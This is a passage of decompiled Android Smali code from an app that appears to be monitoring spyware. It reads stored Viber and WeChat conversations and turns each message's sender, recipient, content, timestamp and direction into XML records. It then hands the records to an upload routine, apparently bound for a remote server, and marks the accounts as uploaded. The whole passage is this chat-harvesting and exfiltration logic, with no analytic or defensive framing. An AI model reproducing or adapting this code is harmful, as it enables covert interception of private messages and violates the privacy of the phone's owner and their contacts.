    .line 65
    const-string v6, "<Conversation><GroupChat>"

    .line 66
    .line 67
    invoke-direct {v5, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 68
    .line 69
    .line 70
    iget-object v6, v4, Lj1/u;->n:Ljava/lang/String;

    .line 71
    .line 72
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 73
    .line 74
    .line 75
    move-result-object v6

    .line 76
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 77
    .line 78
    .line 79
    const-string v6, "</GroupChat><Sender>"

    .line 80
    .line 81
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 82
    .line 83
    .line 84
    iget-object v6, v4, Lj1/u;->b:Ljava/lang/String;

    .line 85
    .line 86
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 87
    .line 88
    .line 89
    move-result-object v6

    .line 90
    invoke-static {v6}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 91
    .line 92
    .line 93
    move-result-object v6

    .line 94
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 95
    .line 96
    .line 97
    const-string v6, "</Sender><Recipient>"

    .line 98
    .line 99
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 100
    .line 101
    .line 102
    iget-object v6, v4, Lj1/u;->k:Ljava/lang/String;

    .line 103
    .line 104
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 105
    .line 106
    .line 107
    move-result-object v6

    .line 108
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 109
    .line 110
    .line 111
    const-string v6, "</Recipient><Content>"

    .line 112
    .line 113
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 114
    .line 115
    .line 116
    iget-object v6, v4, Lj1/u;->c:Ljava/lang/String;

    .line 117
    .line 118
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 119
    .line 120
    .line 121
    move-result-object v6

    .line 122
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 123
    .line 124
    .line 125
    const-string v6, "</Content><TimeStamp>"

    .line 126
    .line 127
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 128
    .line 129
    .line 130
    iget-object v6, v4, Lj1/u;->d:Ljava/lang/String;

    .line 131
    .line 132
    const-string v7, ""

    .line 133
    .line 134
    invoke-virtual {v6, v7}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 135
    .line 136
    .line 137
    move-result v6

    .line 138
    if-eqz v6, :cond_2

    .line 139
    .line 140
    :goto_1
    move-object v11, v3

    .line 141
    goto :goto_2

    .line 142
    :cond_2
    iget-object v3, v4, Lj1/u;->d:Ljava/lang/String;

    .line 143
    .line 144
    const-string v6, ""

    .line 145
    .line 146
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 147
    .line 148
    .line 149
    iget-object v6, v4, Lj1/u;->d:Ljava/lang/String;

    .line 150
    .line 151
    invoke-static {v6}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 152
    .line 153
    .line 154
    move-result-wide v6

    .line 155
    long-to-double v6, v6

    .line 156
    const-wide v11, 0x3f50624dd2f1a9fcL    # 0.001

    .line 157
    .line 158
    .line 159
    .line 160
    .line 161
    mul-double v6, v6, v11

    .line 162
    .line 163
    double-to-long v6, v6

    .line 164
    invoke-virtual {v5, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 165
    .line 166
    .line 167
    goto :goto_1

    .line 168
    :goto_2
    const-string v3, "</TimeStamp><Flag>"

    .line 169
    .line 170
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 171
    .line 172
    .line 173
    iget-object v3, v4, Lj1/u;->a:Ljava/lang/String;

    .line 174
    .line 175
    const-string v4, "Incoming"

    .line 176
    .line 177
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 178
    .line 179
    .line 180
    move-result v3

    .line 181
    xor-int/lit8 v3, v3, 0x1

    .line 182
    .line 183
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 184
    .line 185
    .line 186
    const-string v3, "</Flag><AppName>13</AppName></Conversation>"

    .line 187
    .line 188
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 189
    .line 190
    .line 191
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    .line 192
    .line 193
    .line 194
    if-nez v10, :cond_4

    .line 195
    .line 196
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 197
    .line 198
    .line 199
    move-result-object v4

    .line 200
    sget-object v5, Ll/e;->o:Ljava/lang/String;

    .line 201
    .line 202
    new-instance v2, Ljava/lang/StringBuilder;

    .line 203
    .line 204
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 205
    .line 206
    .line 207
    const-string v3, " Viber "

    .line 208
    .line 209
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 210
    .line 211
    .line 212
    invoke-virtual {v2, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 213
    .line 214
    .line 215
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 216
    .line 217
    .line 218
    move-result-object v6

    .line 219
    const-string v7, "1"

    .line 220
    .line 221
    move-object v2, p1

    .line 222
    move-object v3, p0

    .line 223
    invoke-static/range {v2 .. v7}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 224
    .line 225
    .line 226
    move-result v2

    .line 227
    sput-boolean v2, Lw/f;->g:Z

    .line 228
    .line 229
    new-instance v2, Ljava/lang/StringBuilder;

    .line 230
    .line 231
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 232
    .line 233
    .line 234
    sget-boolean v3, Lw/f;->g:Z

    .line 235
    .line 236
    if-eqz v3, :cond_3

    .line 237
    .line 238
    goto :goto_3

    .line 239
    :cond_3
    sput-boolean v9, Lw/f;->g:Z

    .line 240
    .line 241
    const-string v0, ""
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 242
    .line 243
    monitor-exit v1

    .line 244
    return-object v0

    .line 245
    :cond_4
    :try_start_3
    sget-boolean v3, Lw/f;->g:Z

    .line 246
    .line 247
    if-eqz v3, :cond_8

    .line 248
    .line 249
    rem-int/lit8 v3, v10, 0x64

    .line 250
    .line 251
    if-nez v3, :cond_5

    .line 252
    .line 253
    if-lt v10, v8, :cond_6

    .line 254
    .line 255
    :cond_5
    add-int/lit8 v3, v8, -0x1

    .line 256
    .line 257
    if-ne v10, v3, :cond_8

    .line 258
    .line 259
    :cond_6
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 260
    .line 261
    .line 262
    move-result-object v4

    .line 263
    sget-object v5, Ll/e;->o:Ljava/lang/String;

    .line 264
    .line 265
    new-instance v2, Ljava/lang/StringBuilder;

    .line 266
    .line 267
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 268
    .line 269
    .line 270
    const-string v3, " Viber "

    .line 271
    .line 272
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 273
    .line 274
    .line 275
    invoke-virtual {v2, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 276
    .line 277
    .line 278
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 279
    .line 280
    .line 281
    move-result-object v6

    .line 282
    const-string v7, "1"

    .line 283
    .line 284
    move-object v2, p1

    .line 285
    move-object v3, p0

    .line 286
    invoke-static/range {v2 .. v7}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 287
    .line 288
    .line 289
    move-result v2

    .line 290
    sput-boolean v2, Lw/f;->g:Z

    .line 291
    .line 292
    new-instance v2, Ljava/lang/StringBuilder;

    .line 293
    .line 294
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 295
    .line 296
    .line 297
    sget-boolean v3, Lw/f;->g:Z

    .line 298
    .line 299
    if-eqz v3, :cond_7

    .line 300
    .line 301
    goto :goto_3

    .line 302
    :cond_7
    sput-boolean v9, Lw/f;->g:Z

    .line 303
    .line 304
    const-string v0, ""
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 305
    .line 306
    monitor-exit v1

    .line 307
    return-object v0

    .line 308
    :cond_8
    :goto_3
    add-int/lit8 v10, v10, 0x1

    .line 309
    .line 310
    move-object v3, v11

    .line 311
    goto/16 :goto_0

    .line 312
    .line 313
    :cond_9
    :try_start_4
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 314
    .line 315
    .line 316
    move-result v2

    .line 317
    if-lez v2, :cond_a

    .line 318
    .line 319
    sget-boolean v2, Lw/f;->g:Z

    .line 320
    .line 321
    if-eqz v2, :cond_a

    .line 322
    .line 323
    invoke-virtual {v0, v9}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 324
    .line 325
    .line 326
    move-result-object v0

    .line 327
    check-cast v0, Lj1/u;

    .line 328
    .line 329
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 330
    .line 331
    invoke-static {v0}, Ln1/f;->b2(Ljava/lang/String;)V

    .line 332
    .line 333
    .line 334
    :cond_a
    const-string v0, ""
    :try_end_4
    .catchall {:try_start_4 .. :try_end_4} :catchall_0

    .line 335
    .line 336
    monitor-exit v1

    .line 337
    return-object v0

    .line 338
    :goto_4
    monitor-exit v1

    .line 339
    throw v0
.end method

.method public static declared-synchronized u(Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 26

    .line 1
    move-object/from16 v7, p1

    .line 2
    .line 3
    const-class v8, Lw/f;

    .line 4
    .line 5
    monitor-enter v8

    .line 6
    :try_start_0
    new-instance v9, Ln1/c;

    .line 7
    .line 8
    invoke-direct {v9, v7}, Ln1/c;-><init>(Landroid/content/Context;)V
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 9
    .line 10
    .line 11
    :try_start_1
    new-instance v1, Ljava/util/Vector;

    .line 12
    .line 13
    invoke-direct {v1}, Ljava/util/Vector;-><init>()V

    .line 14
    .line 15
    .line 16
    const-string v2, "Account"

    .line 17
    .line 18
    invoke-virtual {v9, v2}, Ln1/c;->p(Ljava/lang/String;)Ljava/util/Vector;

    .line 19
    .line 20
    .line 21
    move-result-object v2

    .line 22
    if-eqz v2, :cond_1

    .line 23
    .line 24
    invoke-virtual {v2}, Ljava/util/Vector;->isEmpty()Z

    .line 25
    .line 26
    .line 27
    move-result v3

    .line 28
    if-eqz v3, :cond_0

    .line 29
    .line 30
    goto :goto_1

    .line 31
    :cond_0
    :goto_0
    move-object v10, v2

    .line 32
    goto :goto_2

    .line 33
    :catchall_0
    move-exception v0

    .line 34
    move-object v1, v0

    .line 35
    goto/16 :goto_12

    .line 36
    .line 37
    :catch_0
    move-exception v0

    .line 38
    move-object v1, v0

    .line 39
    goto/16 :goto_11

    .line 40
    .line 41
    :cond_1
    :goto_1
    const-string v2, "logChat_WeChat_XmlInfo"

    .line 42
    .line 43
    invoke-static {v7, v2}, Lh0/a;->a(Landroid/content/Context;Ljava/lang/String;)Ljava/util/Vector;

    .line 44
    .line 45
    .line 46
    move-result-object v2

    .line 47
    goto :goto_0

    .line 48
    :goto_2
    invoke-virtual {v10}, Ljava/util/Vector;->isEmpty()Z

    .line 49
    .line 50
    .line 51
    move-result v2

    .line 52
    if-eqz v2, :cond_2

    .line 53
    .line 54
    const-string v1, ""
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 55
    .line 56
    monitor-exit v8

    .line 57
    return-object v1

    .line 58
    :cond_2
    const/4 v11, 0x0

    .line 59
    const/4 v12, 0x0

    .line 60
    :goto_3
    :try_start_2
    invoke-virtual {v10}, Ljava/util/Vector;->size()I

    .line 61
    .line 62
    .line 63
    move-result v2

    .line 64
    if-ge v12, v2, :cond_21

    .line 65
    .line 66
    invoke-virtual {v10, v12}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 67
    .line 68
    .line 69
    move-result-object v2

    .line 70
    move-object v13, v2

    .line 71
    check-cast v13, Ll/b;

    .line 72
    .line 73
    new-instance v2, Ljava/lang/StringBuilder;

    .line 74
    .line 75
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 76
    .line 77
    .line 78
    iget-object v3, v13, Ll/b;->c:Ljava/lang/String;

    .line 79
    .line 80
    invoke-virtual {v1}, Ljava/util/Vector;->clear()V

    .line 81
    .line 82
    .line 83
    const-string v1, "WeChat"

    .line 84
    .line 85
    iget-object v4, v13, Ll/b;->a:Ljava/lang/String;

    .line 86
    .line 87
    invoke-virtual {v9, v1, v3, v4}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 88
    .line 89
    .line 90
    move-result-object v14

    .line 91
    invoke-virtual {v14}, Ljava/util/Vector;->size()I

    .line 92
    .line 93
    .line 94
    move-result v15

    .line 95
    if-nez v15, :cond_4

    .line 96
    .line 97
    move-object/from16 v20, v10

    .line 98
    .line 99
    move/from16 v22, v12

    .line 100
    .line 101
    :cond_3
    const/4 v10, 0x0

    .line 102
    goto/16 :goto_10

    .line 103
    .line 104
    :cond_4
    const-string v1, ""

    .line 105
    .line 106
    move-object/from16 v16, v1

    .line 107
    .line 108
    move-object v6, v3

    .line 109
    const/4 v5, 0x0

    .line 110
    :goto_4
    invoke-virtual {v14}, Ljava/util/Vector;->size()I

    .line 111
    .line 112
    .line 113
    move-result v1

    .line 114
    if-ge v5, v1, :cond_7

    .line 115
    .line 116
    invoke-virtual {v14, v5}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 117
    .line 118
    .line 119
    move-result-object v1

    .line 120
    move-object v4, v1

    .line 121
    check-cast v4, Lj1/u;

    .line 122
    .line 123
    iget-object v1, v4, Lj1/u;->m:Ljava/lang/String;

    .line 124
    .line 125
    const-string v3, "-1"

    .line 126
    .line 127
    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 128
    .line 129
    .line 130
    move-result v1

    .line 131
    if-eqz v1, :cond_5

    .line 132
    .line 133
    move v11, v5

    .line 134
    move-object/from16 v20, v10

    .line 135
    .line 136
    move/from16 v22, v12

    .line 137
    .line 138
    move-object/from16 v23, v13

    .line 139
    .line 140
    goto/16 :goto_e

    .line 141
    .line 142
    :cond_5
    iget-object v1, v4, Lj1/u;->m:Ljava/lang/String;

    .line 143
    .line 144
    const-string v3, "1"

    .line 145
    .line 146
    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 147
    .line 148
    .line 149
    move-result v1

    .line 150
    if-nez v1, :cond_8

    .line 151
    .line 152
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    .line 153
    .line 154
    .line 155
    move-result v1

    .line 156
    if-lez v1, :cond_8

    .line 157
    .line 158
    invoke-static {v2}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 159
    .line 160
    .line 161
    move-result-object v3

    .line 162
    sget-object v17, Ll/e;->o:Ljava/lang/String;

    .line 163
    .line 164
    new-instance v1, Ljava/lang/StringBuilder;

    .line 165
    .line 166
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 167
    .line 168
    .line 169
    const-string v2, " wechat "

    .line 170
    .line 171
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 172
    .line 173
    .line 174
    invoke-virtual {v1, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 175
    .line 176
    .line 177
    const-string v2, "\n"

    .line 178
    .line 179
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 180
    .line 181
    .line 182
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 183
    .line 184
    .line 185
    move-result-object v18

    .line 186
    const-string v19, "1"

    .line 187
    .line 188
    move-object/from16 v1, p1

    .line 189
    .line 190
    move-object/from16 v2, p0

    .line 191
    .line 192
    move-object/from16 v20, v4

    .line 193
    .line 194
    move-object/from16 v4, v17

    .line 195
    .line 196
    move/from16 v21, v5

    .line 197
    .line 198
    move-object/from16 v5, v18

    .line 199
    .line 200
    move-object/from16 v17, v6

    .line 201
    .line 202
    move-object/from16 v6, v19

    .line 203
    .line 204
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 205
    .line 206
    .line 207
    move-result v1

    .line 208
    sput-boolean v1, Lw/f;->g:Z

    .line 209
    .line 210
    new-instance v18, Ljava/lang/StringBuilder;

    .line 211
    .line 212
    invoke-direct/range {v18 .. v18}, Ljava/lang/StringBuilder;-><init>()V

    .line 213
    .line 214
    .line 215
    sget-boolean v1, Lw/f;->g:Z

    .line 216
    .line 217
    if-eqz v1, :cond_6

    .line 218
    .line 219
    const-string v2, "Account"

    .line 220
    .line 221
    const-string v3, "Upload"

    .line 222
    .line 223
    const-string v5, "account"

    .line 224
    .line 225
    iget-object v6, v13, Ll/b;->a:Ljava/lang/String;

    .line 226
    .line 227
    move-object v1, v9

    .line 228
    move-object/from16 v4, v17

    .line 229
    .line 230
    invoke-virtual/range {v1 .. v6}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 231
    .line 232
    .line 233
    move-object/from16 v6, v18

    .line 234
    .line 235
    goto :goto_5

    .line 236
    :cond_6
    sput-boolean v11, Lw/f;->g:Z

    .line 237
    .line 238
    :cond_7
    move-object/from16 v20, v10

    .line 239
    .line 240
    move/from16 v22, v12

    .line 241
    .line 242
    move-object/from16 v23, v13

    .line 243
    .line 244
    goto/16 :goto_f

    .line 245
    .line 246
    :cond_8
    move-object/from16 v20, v4

    .line 247
    .line 248
    move/from16 v21, v5

    .line 249
    .line 250
    move-object/from16 v17, v6

    .line 251
    .line 252
    move-object v6, v2

    .line 253
    :goto_5
    new-instance v1, Ljava/lang/StringBuilder;

    .line 254
    .line 255
    new-instance v2, Ljava/lang/StringBuilder;

    .line 256
    .line 257
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 258
    .line 259
    .line 260
    const-string v3, "<Conversation><GroupChat>"

    .line 261
    .line 262
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 263
    .line 264
    .line 265
    move-object/from16 v5, v20

    .line 266
    .line 267
    iget-object v3, v5, Lj1/u;->n:Ljava/lang/String;

    .line 268
    .line 269
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 270
    .line 271
    .line 272
    move-result-object v3

    .line 273
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 274
    .line 275
    .line 276
    const-string v3, "</GroupChat><Sender>"

    .line 277
    .line 278
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 279
    .line 280
    .line 281
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 282
    .line 283
    .line 284
    move-result-object v2

    .line 285
    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 286
    .line 287
    .line 288
    iget-object v2, v5, Lj1/u;->b:Ljava/lang/String;

    .line 289
    .line 290
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 291
    .line 292
    .line 293
    move-result-object v2

    .line 294
    invoke-static {v2}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 295
    .line 296
    .line 297
    move-result-object v2

    .line 298
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 299
    .line 300
    .line 301
    const-string v2, "</Sender><Recipient>"

    .line 302
    .line 303
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 304
    .line 305
    .line 306
    iget-object v2, v5, Lj1/u;->k:Ljava/lang/String;

    .line 307
    .line 308
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 309
    .line 310
    .line 311
    move-result-object v2

    .line 312
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 313
    .line 314
    .line 315
    const-string v2, "</Recipient><Content>"

    .line 316
    .line 317
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 318
    .line 319
    .line 320
    iget-object v2, v5, Lj1/u;->m:Ljava/lang/String;

    .line 321
    .line 322
    const-string v3, "1"

    .line 323
    .line 324
    invoke-virtual {v2, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 325
    .line 326
    .line 327
    move-result v2

    .line 328
    if-nez v2, :cond_a

    .line 329
    .line 330
    iget-object v2, v5, Lj1/u;->c:Ljava/lang/String;

    .line 331
    .line 332
    invoke-static {v7, v2}, Lw/f;->V(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 333
    .line 334
    .line 335
    move-result-object v3

    .line 336
    if-nez v3, :cond_9

    .line 337
    .line 338
    move-object/from16 v16, v2

    .line 339
    .line 340
    move-object v2, v6

    .line 341
    move-object/from16 v20, v10

    .line 342
    .line 343
    move/from16 v22, v12

    .line 344
    .line 345
    move-object/from16 v23, v13

    .line 346
    .line 347
    move-object/from16 v6, v17

    .line 348
    .line 349
    move/from16 v11, v21

    .line 350
    .line 351
    goto/16 :goto_e

    .line 352
    .line 353
    :cond_9
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 354
    .line 355
    .line 356
    move-object/from16 v16, v2

    .line 357
    .line 358
    goto :goto_6

    .line 359
    :cond_a
    iget-object v2, v5, Lj1/u;->c:Ljava/lang/String;

    .line 360
    .line 361
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 362
    .line 363
    .line 364
    move-result-object v2

    .line 365
    invoke-static {v2}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 366
    .line 367
    .line 368
    move-result-object v2

    .line 369
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 370
    .line 371
    .line 372
    :goto_6
    const-string v2, "</Content><TimeStamp>"

    .line 373
    .line 374
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 375
    .line 376
    .line 377
    iget-object v2, v5, Lj1/u;->d:Ljava/lang/String;

    .line 378
    .line 379
    const-string v3, ""

    .line 380
    .line 381
    invoke-virtual {v2, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 382
    .line 383
    .line 384
    move-result v2

    .line 385
    if-eqz v2, :cond_b

    .line 386
    .line 387
    move-object/from16 v4, v17

    .line 388
    .line 389
    goto :goto_7

    .line 390
    :cond_b
    iget-object v2, v5, Lj1/u;->d:Ljava/lang/String;

    .line 391
    .line 392
    const-string v3, ""

    .line 393
    .line 394
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 395
    .line 396
    .line 397
    iget-object v3, v5, Lj1/u;->d:Ljava/lang/String;

    .line 398
    .line 399
    invoke-static {v3}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 400
    .line 401
    .line 402
    move-result-wide v3

    .line 403
    invoke-virtual {v1, v3, v4}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 404
    .line 405
    .line 406
    move-object v4, v2

    .line 407
    :goto_7
    const-string v2, "</TimeStamp><Flag>"

    .line 408
    .line 409
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 410
    .line 411
    .line 412
    iget-object v2, v5, Lj1/u;->a:Ljava/lang/String;

    .line 413
    .line 414
    const-string v3, "Incoming"

    .line 415
    .line 416
    invoke-virtual {v2, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 417
    .line 418
    .line 419
    move-result v2

    .line 420
    const/4 v3, 0x1

    .line 421
    xor-int/2addr v2, v3

    .line 422
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 423
    .line 424
    .line 425
    const-string v2, "</Flag><AppName>15</AppName><log_type>1</log_type></Conversation>"

    .line 426
    .line 427
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 428
    .line 429
    .line 430
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    .line 431
    .line 432
    .line 433
    iget-object v1, v5, Lj1/u;->m:Ljava/lang/String;

    .line 434
    .line 435
    const-string v2, "1"

    .line 436
    .line 437
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 438
    .line 439
    .line 440
    move-result v1

    .line 441
    if-nez v1, :cond_17

    .line 442
    .line 443
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->length()I

    .line 444
    .line 445
    .line 446
    move-result v1

    .line 447
    if-lez v1, :cond_12

    .line 448
    .line 449
    new-instance v1, Ljava/io/File;

    .line 450
    .line 451
    iget-object v2, v5, Lj1/u;->c:Ljava/lang/String;

    .line 452
    .line 453
    invoke-direct {v1, v2}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 454
    .line 455
    .line 456
    invoke-static {v1}, Lt/k;->i(Ljava/io/File;)J

    .line 457
    .line 458
    .line 459
    move-result-wide v1

    .line 460
    sget v11, Landroid/os/Build$VERSION;->SDK_INT:I

    .line 461
    .line 462
    const/16 v3, 0x1e

    .line 463
    .line 464
    if-lt v11, v3, :cond_c

    .line 465
    .line 466
    new-instance v3, Ljava/lang/StringBuilder;

    .line 467
    .line 468
    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    .line 469
    .line 470
    .line 471
    move-object/from16 v20, v10

    .line 472
    .line 473
    const-string v10, "uploadWeChat V0. \n"

    .line 474
    .line 475
    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 476
    .line 477
    .line 478
    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 479
    .line 480
    .line 481
    const-string v10, " exist:"

    .line 482
    .line 483
    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 484
    .line 485
    .line 486
    new-instance v10, Ljava/io/File;

    .line 487
    .line 488
    move/from16 v22, v12

    .line 489
    .line 490
    iget-object v12, v5, Lj1/u;->c:Ljava/lang/String;

    .line 491
    .line 492
    invoke-direct {v10, v12}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 493
    .line 494
    .line 495
    invoke-virtual {v10}, Ljava/io/File;->exists()Z

    .line 496
    .line 497
    .line 498
    move-result v10

    .line 499
    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 500
    .line 501
    .line 502
    const-string v10, " FileSize:"

    .line 503
    .line 504
    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 505
    .line 506
    .line 507
    invoke-virtual {v3, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 508
    .line 509
    .line 510
